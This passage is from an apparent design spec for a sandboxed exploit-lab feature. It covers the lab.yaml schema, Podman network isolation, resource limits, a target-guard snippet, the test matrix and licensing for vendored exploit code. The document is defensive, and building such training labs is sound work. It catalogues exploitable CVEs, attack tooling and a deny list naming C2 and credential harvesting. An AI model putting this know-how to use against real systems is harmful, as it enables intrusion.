    class load and the command, then shows the 2.17.1 control failing.

spec:
  target:
    type: compose                  # container | compose | vm | simulator | host-process
    runtime: podman                # podman | qemu | libvirt | host
    compose: target/compose.yaml
    arch: [amd64]
    image_size_mb: 430
    pull_policy: never             # images are prefetched and digest-pinned
    healthcheck:
      type: http
      url: "http://127.0.0.1:${PORT}/solr/"
      expect_status: 200
      timeout_s: 180
      interval_ms: 500
    ports:
      - name: http
        container: 8983
        publish: loopback          # never 0.0.0.0
  network:
    name: "lab-log4shell-${RUN_ID}"
    internal: true                 # required
    egress: deny                   # required
    dns: none
    publish: loopback              # required
    allowed_peers: [attacker, oast]
    target_cidr: "10.42.0.0/24"
  limits:
    cpus: 1.0
    memory_mb: 1024
    memory_swap_mb: 1024           # equal to memory: no swap
    pids: 256
    nofile: 1024
    disk_mb: 2048
    runtime_max_s: 1800
    stop_timeout_s: 10
  safety:
    destructive: execution         # none | availability | integrity | execution | secret_read
    crash_expected: false
    blast_radius: "target container and the lab callback container only"
    forbidden: [persistence, outbound-c2, self-propagation, host-credential-harvest]
    requires_confirmation: false
    warning: null
  content:
    briefing: README.md
    walkthrough: walkthrough.md
    exploit: exploit/exploit.py
    patch: patch.md
    detect: detect.md
    expected: expected.json
  reset:
    strategy: recreate             # recreate | snapshot | volume-wipe
    wipe_volumes: true
    verify: [no_containers, no_network, no_ports, no_volumes, no_processes]
  requires:
    podman: ">=5.0"
    cgroups: v2
    kvm: false
    hwsim: false
    bluez: false
    avx512vbmi: false
    iso: null
  licenses:
    target: "Apache-2.0 (Solr 8.11.0); Vulhub MIT (compose)"
    exploit: "MIT (reimplemented from kozmer/log4j-shell-poc)"
    redistributable: true
    notes: "The Vulhub image is rebuilt from Apache source; no proprietary media."
  tests: [T1, T2, T3, T4, T5, T6, T7]
```

### 7.2 Field reference

| Group | Field | Type | Required | Rule |
|---|---|---|---|---|
| metadata | `id` | slug | yes | `^[a-z0-9][a-z0-9-]{1,40}$`, unique |
| metadata | `cves` | string[] | yes | At least one; `platform` labs use `[]` |
| metadata | `tier` | 1–3 | yes | Tier 1 requires `effort in [S, M]` and `target.runtime == podman` |
| metadata | `category` | enum | yes | `web`, `network`, `windows`, `router`, `wifi`, `ble`, `dos`, `recent`, `platform` |
| metadata | `difficulty` | enum | yes | `beginner`, `intermediate`, `advanced` |
| metadata | `effort` | S/M/L/XL | yes | L/XL requires a `notes` field explaining the cost |
| metadata | `educational_value` | low/medium/high | yes | high requires a one-sentence `summary` |
| target | `type` | enum | yes | `container`, `compose`, `vm`, `simulator`, `host-process` |
| target | `runtime` | enum | yes | `podman`, `qemu`, `libvirt`, `host` |
| target | `arch` | string[] | yes | `amd64`, `arm64`; a lab whose arch does not match the host is hidden |
| target | `pull_policy` | enum | yes | `never` for labs; `if-not-present` only for the prefetch UI |
| target | `healthcheck` | object | yes | Must be a poll, never a fixed sleep |
| network | `internal` | bool | yes | Must be `true`; validator rejects `false` |
| network | `egress` | enum | yes | Must be `deny`; validator rejects `allow` |
| network | `publish` | enum | yes | Must be `loopback`; validator rejects `all` |
| network | `target_cidr` | CIDR | yes | Must be RFC1918 and must not overlap the host LAN |
| limits | `cpus`, `memory_mb`, `pids`, `nofile`, `disk_mb` | numbers | yes | All > 0; `memory_swap_mb == memory_mb` |
| limits | `runtime_max_s` | int | yes | 60–14400; a DoS lab must be ≤ 900 |
| safety | `destructive` | enum | yes | `none`, `availability`, `integrity`, `execution`, `secret_read`; every lab needs `blast_radius` |
| safety | `crash_expected` | bool | yes | `true` requires `destructive in [availability, execution]` and T6 |
| safety | `forbidden` | string[] | yes | Always includes the four forbidden classes |
| reset | `strategy` | enum | yes | `vm` requires `snapshot`; `container` requires `recreate` |
| reset | `verify` | enum[] | yes | Must include `no_containers`, `no_network`, `no_ports` |
| requires | `kvm` | bool | yes | `target.type == vm` requires `true` |
| requires | `iso` | object/null | yes | If set: `{name, sha256, license_ack: true, url?}`; never bundled |
| licenses | `redistributable` | bool | yes | `false` forbids shipping the target image; the UI must say "user-supplied" |
| tests | `tests` | enum[] | yes | T1–T8; T6 required for destructive labs |

### 7.3 Validation rules (the guard script)

1. `network.internal == true` and `network.egress == "deny"`; there is no override.
2. `network.publish == "loopback"`; `ports[].publish` may not be `all`.
3. `target.runtime == "podman"` implies `network.internal`; a lab may not use `--network=host`.
4. `target.type == "vm"` implies `requires.kvm == true`, `reset.strategy == "snapshot"`, and a host-only network with `<forward mode='none'/>`.
5. `requires.iso` implies `licenses.redistributable == false` and `license_ack: true`; the build script must verify the SHA-256 before use.
6. `safety.crash_expected == true` implies `tests` includes `T6` and `limits.runtime_max_s <= 900`.
7. `safety.destructive != "none"` implies a non-empty `blast_radius`; `crash_expected == true` or `destructive == "availability"` also requires a `warning` shown in the UI.
8. `metadata.tier == 1` implies `effort in [S, M]` and `target.runtime == "podman"`.
9. `target.arch` must contain the host arch, or the lab is hidden; `arm64` hosts do not silently run `amd64` images.
10. Every exploit file must contain a `target_guard` and the runner must set `STRYKER_LAB_TOKEN`, `STRYKER_LAB_CIDR`, `STRYKER_LAB_ID`.
11. No `privileged: true`. A lab that needs a device (hwsim, BlueZ) uses a host helper with a named verb; the container stays unprivileged.
12. `licenses.redistributable == false` blocks the "Download lab pack" action for that lab; the UI shows "bring your own target".

### 7.4 `expected.json`

```json
{
  "vulnerable": {
    "marker": "uid=0(root)",
    "where": ["response.body", "target:/tmp/stryker-proof"],
    "max_attempts": 3,
    "timeout_s": 120
  },
  "patched": {
    "marker_absent": true,
    "target_healthy": true,
    "max_attempts": 3
  },
  "reset": {
    "ports_closed": true,
    "containers_gone": true,
    "network_gone": true,
    "volumes_gone": true
  },
  "limits": {
    "memory_mb": 1024,
    "pids": 256,
    "host_load_max": 4.0
  }
}
```

The runner compares the observed result with `expected.json`; a lab whose vulnerable run does not produce the marker is a *broken lab*, not a *not-vulnerable target*. That distinction is the whole point of the lab/pack separation.

### 7.5 `sources.lock`

```yaml
fetched_at: 2026-12-13
nvd: "2026-12-13"
kev:
  catalog: "2026.12.11"
  count: 1826
vulhub:
  commit: "<pinned sha>"
  environments_toml_sha256: "<sha>"
metasploit:
  ref: "master"
  tree_sha: "<sha>"
images:
  - ref: "docker.io/vulhub/solr:8.11.0"
    digest: "sha256:<...>"
    size_mb: 430
    license: "Apache-2.0"
```

Every lab release records the exact sources. A lab that cannot be rebuilt from `sources.lock` is not shippable.

---

## 8. Lab content layout

### 8.1 Tree

```
content/lab/
  index.toml                     # generated; do not edit
  sources.lock
  _shared/
    labkit/                      # target guard, HTTP client, evidence writer
    compose/                     # hardened compose defaults, internal network
    vm/                          # libvirt domain template, unattend templates
    ble/                         # Bumble virtual transport helpers
  <lab-id>/
    lab.yaml
    README.md                    # briefing: what, why, what to notice
    target/
      compose.yaml | Containerfile | qemu/domain.xml
      patches/                   # vulnerable and fixed diffs, same build args
      fixtures/                  # decoy files, seed data, flags
    exploit/
      exploit.py                 # annotated; target guard first
      payloads/                  # ysoserial jar, .so, templates (license-checked)
      README.md                  # how to run, expected output
    walkthrough.md               # step by step, with the vulnerable code
    patch.md                     # vendor patch + why it fixes it
    detect.md                    # logs, signatures, mitigations
    expected.json
    licenses/
      target.LICENSE
      exploit.LICENSE
    tests/
      test_lab.py                # T1–T8 for this lab
```

### 8.2 File contracts

| File | Contract |
|---|---|
| `lab.yaml` | Validates against §7; the only source of runtime parameters |
| `README.md` | ≤ 400 words: target, CVE, what to notice, safety badge, time estimate |
| `target/compose.yaml` | No `network_mode: host`, no `privileged`, no host bind mounts except `./fixtures:ro` |
| `target/Containerfile` | `ARG VERSION`; the same file builds vulnerable and patched; no network at runtime |
| `exploit/exploit.py` | Starts with `assert_target_allowed()`; refuses public IPs, host interfaces, and any IP outside `STRYKER_LAB_CIDR`; prints a single machine-readable result line |
| `walkthrough.md` | Explains the vulnerable function, the trigger, the effect, and the evidence; links to the patch and the detection |
| `patch.md` | The vendor patch/diff, the configuration mitigation, and the re-run that fails |
| `detect.md` | At least one log signature, one network signature, and one host artifact; says which are reliable |
| `expected.json` | Vulnerable marker, patched absence, reset checks, limits |
| `licenses/` | The target and exploit licenses; a `redistributable: false` lab must say "do not ship" |

### 8.3 Authoring checklist

1. The lab starts with `pull_policy: never` from a digest-pinned image.
2. The healthcheck is a poll with a timeout, not a sleep.
3. The exploit has a target guard and refuses anything outside the lab CIDR.
4. The vulnerable run produces the `expected.json` marker on the first or second attempt.
5. The patched run produces no marker and the target stays healthy.
6. `reset` is idempotent and leaves no container, network, volume, port, or process.
7. A destructive run stays inside the cgroup limits and the host stays responsive.
8. The walkthrough names the vulnerable function and links the patch.
9. The detection file has at least one signature that is not the exploit string itself.
10. The license file is present and the `redistributable` flag is honest.

---

## 9. Runtime, isolation and containment

### 9.1 The three planes

| Plane | Runs | Privilege | Reaches |
|---|---|---|---|
| **Lab plane** | target, attacker, callback, OAST | rootless Podman, `--cap-drop=ALL`, `no-new-privileges` | only the lab bridge |
| **Control plane** | `stryker-lab` runner, healthchecks, reset | user session, no network namespace change | Podman API/CLI over the user socket |
| **Host plane** | the app UI, the host LAN, the real adapter | normal user | never touched by a lab packet |

The lab runner is the only component that crosses planes, and it only does so with argv arrays (no shell). The exploit never runs on the host; it runs in the attacker container, or in a `podman exec` inside the target for the guided shell.

### 9.2 Network isolation

**Default design.** A per-lab rootless bridge network with `--internal`, no default route, no DNS, and a loopback-only published port for the UI:

```text
podman network create --internal --subnet 10.42.<n>.0/24 lab-<id>-<nonce>
podman run --network lab-<id>-<nonce> --publish 127.0.0.1::8080 ...
```

`--internal` removes the default route and NAT. The container can still reach the bridge gateway (the host side of the bridge), so the runner must add one egress rule inside the rootless network namespace:

```text
podman unshare --rootless-netns nft add rule inet stryker egress ip daddr <gateway> drop   # table/chain created by the runner
```

**Why this is needed.** Rootless Podman's bridge lives in a rootless network namespace; the host side has an address. Without the rule, a target can reach host services bound to `0.0.0.0` on that address. Dropping the gateway leaves only the lab subnet. The published port is proxied by `rootlessport` on the host loopback, so the UI still works.

**What the test proves.** From the target and from the attacker:

| Destination | Expected |
|---|---|
| `10.42.<n>.<peer>` | reachable (the lab peer) |
| `10.42.<n>.1` (gateway) | timeout |
| host LAN IP (e.g. `192.168.1.10`) | timeout |
| `1.1.1.1`, `8.8.8.8` | timeout |
| `169.254.169.254` | timeout |
| `host.containers.internal` | unresolved/timeout |
| DNS name | NXDOMAIN/timeout |

**Published port.** `podman port` must show `127.0.0.1:<port>`, never `0.0.0.0:<port>`. A test asserts `ss -ltn` has no `0.0.0.0` line for the lab port. All lab ports are above 1024; if a target insists on 80/443, publish 8080/8443 and rewrite the exploit's URL, rather than lowering `net.ipv4.ip_unprivileged_port_start`.

**No host mounts.** The only bind mount is `./fixtures:ro` and the lab's own named volume. No `/var/run/podman/podman.sock`, no `$HOME`, no `/`, no `/dev`.

### 9.3 Resource limits and DoS containment

Starting points (tune per lab):

| Lab class | CPU | Memory | PIDs | Wall clock |
|---|---:|---:|---:|---:|
| Tiny service (vsftpd, Shellshock, telnetd, Vite) | 0.5 | 128–256 MB | 64–128 | 10 min |
| Java app (Jenkins, OFBiz, TeamCity, WebLogic) | 1–2 | 1–4 GB | 256–512 | 30 min |
| GitLab / Confluence | 4 | 6 GB / 3 GB | 1024 | 45 min |
| PHP2Shell (destructive) | 1 | 512 MB | 128 | 5 min |
| HTTP/2 rapid reset (destructive) | 0.5 attacker + 1 target | 256 MB + 512 MB | 128 each | 5 min |
| Windows VM | 2 vCPU | 4 GB | — | 45 min |
| Metasploitable3 | 2 vCPU | 4.5 GB | — | 60 min |

Mechanisms:

- **cgroup v2** via `--cpus`, `--memory`, `--memory-swap` (equal to memory, so no swap), `--pids-limit`, `--ulimit nofile`.
- **Wall clock** via the runner: `podman stop --time 10` at `runtime_max_s`; a second `podman kill` if it does not exit.
- **OOM observation**: read `memory.events` (`oom`, `oom_kill`) and `cpu.stat` from the container's cgroup; a lab that OOMs is still "contained" if the host did not.
- **Host watchdog**: sample `loadavg`, `MemAvailable`, and the app's own UI latency before/during/after. A destructive lab passes only if the host stays responsive.
- **Traffic shaping**: the lab traffic never leaves the bridge; add a `tc` police rule on the target veth inside the rootless netns if a lab can saturate the bridge (rapid reset, SYN flood). The host NIC is not involved.
- **Disk**: a named volume with a size cap (`--storage-opt size=` on xfs+pquota, or a `tmpfs` with `size=` for scratch). Do not let a log flood fill the host.

**What can happen to the target.** PHP2Shell can kill Apache children; BlueKeep/SMBGhost can BSOD the VM; Realtek can reboot the emulated router; HTTP/2 can make nginx unresponsive. All four are *expected* and are covered by T6. The host must not be.

### 9.4 Image cache and supply chain

- `stryker lab prefetch <id>` is the only online step; it pulls the digest-pinned image and writes `sources.lock`.
- `stryker lab start` runs with `--pull=never`; a missing image is a clear error, not a silent download.
- Images are pinned by digest, not tag. The UI shows the digest and size.
- `vulhub/*` images are rebuilt from the Vulhub `Containerfile` where possible; the app ships the compose file, not the image, for proprietary targets.
- The prefetch step is the only place that can reach the internet; the lab run is offline by construction.

### 9.5 Target guard

Every exploit starts with the same check:

```python
def assert_target_allowed(target: str) -> None:
    token = os.environ["STRYKER_LAB_TOKEN"]
    cidr = ipaddress.ip_network(os.environ["STRYKER_LAB_CIDR"])
    ip = ipaddress.ip_address(socket.gethostbyname(target))
    assert ip in cidr, "target is outside the lab network"
    assert not ip.is_global, "public targets are forbidden"
    assert token == os.environ["STRYKER_LAB_TOKEN_EXPECTED"]
```

The runner sets the token; the exploit refuses to run without it. A user cannot copy the exploit out of the app and point it at a real host without editing the code, and the UI never offers a target field for the lab exploit. This is a guardrail, not a security boundary; the boundary is the network namespace.

### 9.6 Cleanup and crash recovery

Teardown order:

1. Stop the attacker and callback containers.
2. Stop the target (`--time 10`).
3. Remove containers by label `stryker.lab.id=<id>`.
4. Remove the network by name.
5. Remove the volumes by label.
6. Remove the scratch directory.
7. Kill the process group of any host helper (hwsim, BLE).
8. Verify: no containers, no network, no volumes, no listening port, no process, no nft rule.

On startup, the runner scans for stale labels and performs the same teardown. A crash mid-lab must not leave a published port. The test kills the runner with `SIGKILL` and then runs the recovery path.

---

## 10. Podman rootless vs QEMU vs VirtualBox

The table assumes an x86_64 host. On ARM, only the multi-arch images run natively; every `vulhub/*` image inspected is `amd64`-only.

| Lab | Rootless Podman | Needs host helper | Needs QEMU/KVM | Needs VirtualBox | Notes |
|---|---|---|---|---|---|
| Log4Shell, Spring4Shell, PHP2Shell, Vite, React2Shell, Jenkins, Shellshock, vsftpd | yes | no | no | no | The Tier 1 core |
| Next.js, Tomcat (both), Struts2, OFBiz, TeamCity, WebLogic, SambaCry, Heartbleed, Erlang, WordPress | yes | no | no | no | Tier 2; heavy images for TeamCity/WebLogic |
| GitLab (both CVEs), Confluence (incl. Axis), Jira, ColdFusion | yes | no | no | no | Heavy; proprietary for Confluence/Jira/ColdFusion |
| n8n, Langflow, telnetd, HTTP/2 | yes | no | no | no | Small images |
| ingress-nginx | yes (kind) | no | no | no | Needs a kind cluster; Podman provider |
| Java2Shell | yes (conditional) | no | no | no | Hidden without AVX-512 VBMI; a QEMU TCG fallback is experimental and slow |
| Windows (EternalBlue, BlueKeep, SMBGhost, Zerologon, PrintNightmare, PetitPotam) | no | no | yes | optional | User-supplied ISO; host-only network; snapshots |
| Metasploitable2/3 | no | no | yes | optional | MS3's Vagrant path uses VirtualBox; QEMU is preferred |
| OpenWrt | no | no | yes | no | x86 image; no Wi-Fi emulation |
| Realtek SIP | no | no | yes (FirmAE) | no | User-supplied firmware; high effort |
| WPS Pixie Dust, KRACK | no | yes (`mac80211_hwsim`, `nohwcrypt`) | optional | no | Host netns; never the internal adapter |
| WhisperPair, TTLock, Fast Pair simulator | yes (Bumble TCP) | no | no | no | No radio; simulator only |
| Real BLE verification | no | yes (BlueZ/D-Bus) | no | no | Optional, user-owned device |

**Decision to make.** AGENTS.md currently says "No chroot, no QEMU/UML, no VNC". The VM tiers above require an exception. The least invasive option is an *optional* `libvirt`/QEMU backend that the user installs and enables in Settings; the app never bundles QEMU, never runs a VM by default, and never exposes VNC (it uses a serial console). If that exception is not acceptable, drop Tier 3 VM labs and keep the container catalog; the report's Tier 1/2 plan is unaffected.

---

## 11. Test matrix

The lab is only trustworthy if these tests are automated. Each lab declares the subset it needs in `lab.yaml`; the guard script fails the build if a required test is missing.

### 11.1 Invariants

| ID | Invariant | How it is tested | Pass criterion |
|---|---|---|---|
| **T1** | Target starts | `podman compose up -d`, poll health with exponential backoff under one 180 s patience | Healthy within the timeout; the port is `127.0.0.1` only |
| **T2** | Exploit works on the vulnerable target | Run the annotated exploit N times (N=3, or 10 for probabilistic labs) | Marker present N/N for deterministic labs, ≥ N−1 for probabilistic; no host artifact |
| **T3** | Patch makes it fail | Same exploit against the patched control (same Containerfile with `ARG VERSION=fixed`, or a digest-pinned fixed image) | Marker absent every time; target healthy |
| **T4** | Reset removes everything | `reset`, then inspect containers, networks, volumes, ports, processes, nft rules | All empty; reset is idempotent; also after `SIGKILL` |
| **T5** | No host/LAN route | From target and attacker, probe gateway, host LAN IP, public IPs, metadata IP, DNS | All time out; only lab peers reachable; published port is loopback |
| **T6** | Limits contain DoS | Run the destructive variant; sample host load/memory and cgroup events | Host stays responsive; the container hits at least one limit; lab stops within `runtime_max_s` |
| **T7** | No escape surface | Inspect mounts, capabilities, seccomp, cgroup, sockets, `/dev` | No host mount, no podman socket, no capability outside the rootless user namespace, no `/dev/kvm` |
| **T8** | VM reset works | Snapshot, run destructive exploit, revert, re-check IP/MAC/health | Revert restores the pre-run state; no forward to the LAN; no shared folder |

### 11.2 Per-lab matrix

`●` = required, `○` = optional, `—` = not applicable.

| Lab | T1 | T2 | T3 | T4 | T5 | T6 | T7 | T8 |
|---|:-:|:-:|:-:|:-:|:-:|:-:|:-:|:-:|
| log4shell | ● | ● | ● | ● | ● | ○ | ● | — |
| spring4shell | ● | ● | ● | ● | ● | ○ | ● | — |
| php2shell | ● | ● | ● | ● | ● | ● | ● | — |
| vite | ● | ● | ● | ● | ● | ○ | ● | — |
| react2shell | ● | ● | ● | ● | ● | ○ | ● | — |
| jenkins | ● | ● | ● | ● | ● | ○ | ● | — |
| shellshock | ● | ● | ● | ● | ● | ○ | ● | — |
| vsftpd | ● | ● | ● | ● | ● | ○ | ● | — |
| nextjs | ● | ● | ● | ● | ● | — | ● | — |
| tomcat-partial-put | ● | ● | ● | ● | ● | ● | ● | — |
| struts2 | ● | ● | ● | ● | ● | ○ | ● | — |
| ofbiz | ● | ● | ● | ● | ● | ○ | ● | — |
| gitlab-file-read | ● | ● | ● | ● | ● | ● | ● | — |
| teamcity-bypass | ● | ● | ● | ● | ● | ○ | ● | — |
| weblogic | ● | ● | ● | ● | ● | ● | ● | — |
| sambacry | ● | ● | ● | ● | ● | ○ | ● | — |
| heartbleed | ● | ● | ● | ● | ● | — | ● | — |
| erlang-ssh | ● | ● | ● | ● | ● | ○ | ● | — |
| wordpress | ● | ● | ● | ● | ● | ○ | ● | — |
| tomcat-tribes | ● | ● | ● | ● | ● | ● | ● | — |
| confluence-* | ● | ● | ● | ● | ● | ● | ● | — |
| gitlab-exiftool | ● | ● | ● | ● | ● | ● | ● | — |
| jira / coldfusion | ● | ● | ● | ● | ● | ● | ● | — |
| teamcity-* | ● | ● | ● | ● | ● | ● | ● | — |
| n8n / langflow | ● | ● | ● | ● | ● | ○ | ● | — |
| telnetd | ● | ● | ● | ● | ● | — | ● | — |
| http2-rapid-reset | ● | ● | ● | ● | ● | ● | ● | — |
| ingress-nginx | ● | ● | ● | ● | ● | ● | ● | — |
| java2shell | ● | ● | ● | ● | ● | ● | ● | — |
| axis-confluence | ● | ● | ● | ● | ● | ● | ● | — |
| eternalblue | ● | ● | ● | ● | ● | ● | ● | ● |
| bluekeep | ● | ● | ● | ● | ● | ● | ● | ● |
| smbghost | ● | ● | ● | ● | ● | ● | ● | ● |
| zerologon | ● | ● | ● | ● | ● | ● | ● | ● |
| printnightmare | ● | ● | ● | ● | ● | ● | ● | ● |
| petitpotam | ● | ● | ● | ● | ● | ● | ● | ● |
| metasploitable2/3 | ● | ● | ○ | ● | ● | ● | ● | ● |
| wps / krack | ● | ● | ● | ● | ● | ● | ● | — |
| whisperpair / ttlock | ● | ● | ● | ● | ● | — | ● | — |

### 11.3 What each test looks like

**T1 — start.** The runner calls `podman compose up -d --wait` (or starts the VM) and polls the healthcheck. It must not use `sleep`. If the healthcheck fails, capture `podman logs`, `podman inspect`, and the compose file, then tear down. A lab that needs 10 minutes (GitLab, Confluence) has a longer patience, but the same loop.

**T2 — exploit.** The exploit runs in the attacker container with the target guard environment. The evidence is written to `expected.json`'s `where` locations. For probabilistic labs (PHP2Shell, BlueKeep, KRACK), the test allows N attempts and records the success rate; the lab must state the rate in the walkthrough. A "works sometimes" lab is acceptable; a "works once in a demo" lab is not.

**T3 — patch.** The patched control is built from the same `Containerfile` with `ARG VERSION=<fixed>` (or the same compose with a different image digest). The test runs the same exploit and asserts the marker is absent. A patch that breaks the service is a failed control; a WAF that blocks the string is not a patch and must be labeled a mitigation.

**T4 — reset.** After a normal run and after a `SIGKILL` of the runner, reset runs. The test asserts:
- `podman ps -a --filter label=stryker.lab.id=<id>` is empty;
- `podman network ls` has no lab network;
- `podman volume ls` has no lab volume;
- `ss -ltn` has no lab port;
- `pgrep -f stryker-lab` is empty;
- `nft list ruleset` in the rootless netns has no lab rule;
- the scratch dir is gone.

**T5 — isolation.** From inside the target and the attacker, run a probe script (not the exploit) that tries every destination in §9.2. The test also inspects the compose file for `network_mode: host`, `privileged`, `ports: 0.0.0.0`, and host bind mounts. A lab that fails T5 is not shippable, regardless of T2.

**T6 — DoS.** Run the destructive variant with the declared limits. Sample on the host every 250 ms: `loadavg`, `MemAvailable`, and a UI ping. Pass if:
- the host's 1-minute load stays below `4 × vCPU` (tune),
- `MemAvailable` stays above 10%,
- the app UI responds within 2 s,
- the container hits its memory/CPU limit (cgroup stats),
- the runner stops the lab within `runtime_max_s`,
- no host process is killed by the OOM killer.

For VM labs, the same test runs inside the VM; the host only sees the VM's cgroup.

**T7 — escape.** Inside the target: `capsh --print`, `mount`, `cat /proc/1/cgroup`, `ls /var/run`, `ls /dev`. Assert no effective capabilities, no host mount, no podman/docker socket, no `/dev/kvm`, no `/dev/mem`, no host home. The exploit's shell is in the target; the test must not find a path out.

**T8 — VM reset.** Before the run, record the VM's IP, MAC, and a file hash. Run the destructive exploit. `virsh snapshot-revert`, wait for the console, re-check IP/MAC/hash. Assert the libvirt network has `<forward mode='none'/>`, no `<interface type='bridge'>`, no shared filesystem, no USB redirection, and `graphics type='none'`.

---

## 12. Build order and effort

### 12.1 M4B — lab foundation (2–3 weeks)

- `lab.yaml` schema + validator + `expected.json`.
- Runner: Podman lifecycle, internal network, loopback publish, cgroup limits, reset, recovery.
- Target guard + `STRYKER_LAB_TOKEN`.
- UI: catalog, start/stop/reset, `LAB` badge, embedded terminal.
- Three labs: **vsftpd** (tiny, proves the pipeline), **Vite** (current, small), **Log4Shell** (callback container, proves multi-container networking).
- Tests T1, T4, T5, T7 on those three.

**Exit criterion:** a fresh host can run the three labs offline after a prefetch, and a `SIGKILL` during a run leaves no port or container.

### 12.2 M5B — exploit library (4–6 weeks)

- Tier 1 remainder: Spring4Shell, PHP2Shell, React2Shell, Jenkins, Shellshock.
- Tier 2 first wave: Next.js, Tomcat 24813, Struts2, OFBiz, SambaCry, Heartbleed, Erlang, WordPress.
- Patch controls and detection pages for every lab.
- T2, T3, T6 for every Tier 1 lab; T6 for PHP2Shell and Tomcat 24813.

**Exit criterion:** every Tier 1 lab has a vulnerable and a patched run in CI, and the PHP2Shell DoS run leaves the host responsive.

### 12.3 M6 — VM and radio tier (optional, 4–8 weeks)

- libvirt backend, user-supplied ISO flow, unattend templates, snapshots, serial console.
- EternalBlue on MS3/Win7; BlueKeep scanner; Zerologon DC; PrintNightmare.
- hwsim helper, WPS simulator, KRACK only on a dedicated host.
- Bumble Fast Pair simulator, WhisperPair, TTLock.

**Exit criterion:** the VM tier is off by default, every VM lab has a snapshot revert test, and the hwsim helper cannot touch the internal adapter (tested).

### 12.4 Effort table

| Work | Effort | Risk |
|---|---|---|
| Schema + validator + runner skeleton | 5–8 days | Medium: rootless networking edge cases |
| Tier 1 labs (8) | 8–12 days | Low–medium: PHP2Shell calibration |
| Tier 2 labs (12) | 12–18 days | Medium: GitLab/WebLogic/TeamCity images |
| Tier 3 web (14 core + 14 electives) | 20–30 days | High: licenses, heavy images |
| Windows tier (6) | 15–25 days | High: ISOs, snapshots, unreliable exploits |
| Wi-Fi tier (2) | 8–12 days | High: host kernel, `nohwcrypt` |
| BLE tier (3) | 8–12 days | Medium: Bumble simulator |
| Tests + CI | 8–10 days | Medium: DoS test stability |

---

## 13. Legal and licensing

### 13.1 Targets

| Media | License | What the app may do |
|---|---|---|
| **Windows eval ISO** | [Microsoft Evaluation Center](https://www.microsoft.com/en-us/evalcenter/) license: 180 days, evaluation only, no redistribution, no production | Require a user-supplied ISO + SHA-256 + explicit acknowledgement. Never bundle. Never download automatically. |
| **Windows 7 / Server 2008 R2** | No current Microsoft eval media; EOL | User-supplied only. Do not link to third-party ISOs. State that the user is responsible for the license. |
| **Metasploitable2** | BSD / GPLv2 ([SourceForge](https://sourceforge.net/projects/metasploitable/)) | May be offered as a download from the official SourceForge page; check the current terms at install time. |
| **Metasploitable3** | BSD-style for the project scripts ([repo](https://github.com/rapid7/metasploitable3)) | The Windows ISO inside the build is not covered; the Packer build must use a user-supplied ISO. |
| **Vulhub compose files** | MIT | May be vendored with attribution. |
| **Vulhub images with WebLogic, ColdFusion, Confluence, Jira** | Vendor proprietary; the MIT license does not cover the binaries | Do not redistribute. Build locally from user-supplied media, or mark the lab `redistributable: false`. |
| **OpenWrt images** | GPL-2.0 | May be downloaded from the official image server; verify the hash. |
| **Router firmware** | Vendor EULA; usually no redistribution | User-supplied only; no bundled firmware. |
| **Docker Hub images** | Per-image license | Pin the digest; record the license; do not assume the Vulhub MIT license covers the contents. |

### 13.2 Exploit code

| License | Compatible with GPL-3.0 app? | Action |
|---|---|---|
| MIT, BSD-2/3, Apache-2.0, ISC | Yes | Vendor with attribution and the license text. |
| GPL-2.0-or-later, GPL-3.0, LGPL-2.1/3.0 | Yes (LGPL with relinking) | Vendor with attribution; keep the license. |
| GPL-2.0-only | No | Do not vendor; invoke as an external distro package or reimplement. |
| AGPL-3.0 | No (unless the app is AGPL) | Do not vendor; the network clause conflicts with GPL-3.0. |
| No license | No (all rights reserved) | Link only; reimplement the technique; never copy code. |
| Proprietary / evaluation | No | Do not vendor; reference the vendor advisory. |
| NPSL (Nmap scripts) | No | Invoke the installed `nmap` as an external tool; do not bundle the script. |

**Specific notes:**

- **Metasploit Framework** is BSD-3-Clause; modules can be vendored with attribution. Prefer invoking `msfconsole` as an external tool for the VM labs, and reimplement the container exploits so the lab code is ours.
- **ysoserial** is MIT; **marshalsec** MIT; **JNDI-Injection-Exploit** MIT; **Bumble** Apache-2.0; **Impacket** modified Apache license; **pixiewps** GPL-3.0-or-later; **OneShot** AGPL-3.0 (do not bundle); **krackattacks-scripts** has no license file (reference only; hostapd is BSD-3).
- **Exploit-DB** entries have mixed licenses; do not bulk-import. Check each entry.
- **Nuclei templates** are MIT, but a template that creates an admin or writes a JSP is a destructive capability, not a check. Lab-only.

### 13.3 Dual-use and responsible use

- The app is GPL-3.0 and personal/authorized-use only; `TERMS.md` is accepted once.
- The lab ships full exploit code, which is legal in most jurisdictions for authorized testing, but the app must not present it as a service, a hosted product, or a way to test third-party systems.
- The target guard and the internal network are the technical expression of "local only". The UI must say, in the lab drawer, "target is local and disposable; no real device is contacted".
- The proof-only CVE pack remains the only surface that touches real devices; it never imports `content/lab/` code, and the lab never imports a pack probe as its exploit.
- Do not add persistence, credential exfiltration, ransomware, or self-propagation to a lab. A shell in the target is the end state; a shell on the host is a bug.

---

## 14. Primary sources

**Vulnerability data**

- NVD 2.0 API: <https://services.nvd.nist.gov/rest/json/cves/2.0>
- CISA KEV JSON (2026.12.11, 1,826 entries): <https://www.cisa.gov/sites/default/files/feeds/known_exploited_vulnerabilities.json>
- CVE.org records: <https://www.cve.org/>
- MITRE CVE Services API: <https://cveawg.mitre.org/api/cve/>

**Lab targets and exploits**

- Vulhub: <https://github.com/vulhub/vulhub> (MIT), environments: <https://vulhub.org/>
- Metasploit Framework: <https://github.com/rapid7/metasploit-framework> (BSD-3-Clause)
- Metasploitable2: <https://sourceforge.net/projects/metasploitable/>
- Metasploitable3: <https://github.com/rapid7/metasploitable3> (BSD-style)
- Bumble: <https://github.com/google/bumble> (Apache-2.0)
- WhisperPair: <https://github.com/KULeuven-COSIC/WhisperPair> (CC-BY-4.0; code UNLICENSED)
- pixiewps: <https://github.com/wiire-a/pixiewps> (GPL-3.0-or-later)
- krackattacks-scripts: <https://github.com/vanhoefm/krackattacks-scripts> (no license file)
- infobyte CVE-2022-27255: <https://github.com/infobyte/cve-2022-27255> (GPL-3.0)

**Advisories cited above**

- Log4Shell: <https://nvd.nist.gov/vuln/detail/CVE-2021-44228>
- Spring4Shell: <https://nvd.nist.gov/vuln/detail/CVE-2022-22965>
- PHP2Shell: <https://sansec.io/research/php2shell>, <https://github.com/php/php-src/security/advisories/GHSA-w8hw-w9fx-j79w>
- Java2Shell: <https://calif.io/java4shell>, <https://openjdk.org/groups/vulnerability/advisories/2026-11-17>
- Vite: <https://github.com/vitejs/vite/security/advisories/GHSA-p4f5-76q4-ffq7>
- React2Shell: <https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components>
- Jenkins: <https://www.jenkins.io/security/advisory/2024-01-24/>, <https://www.jenkins.io/blog/2026/11/18/mitigating-java4shell/>
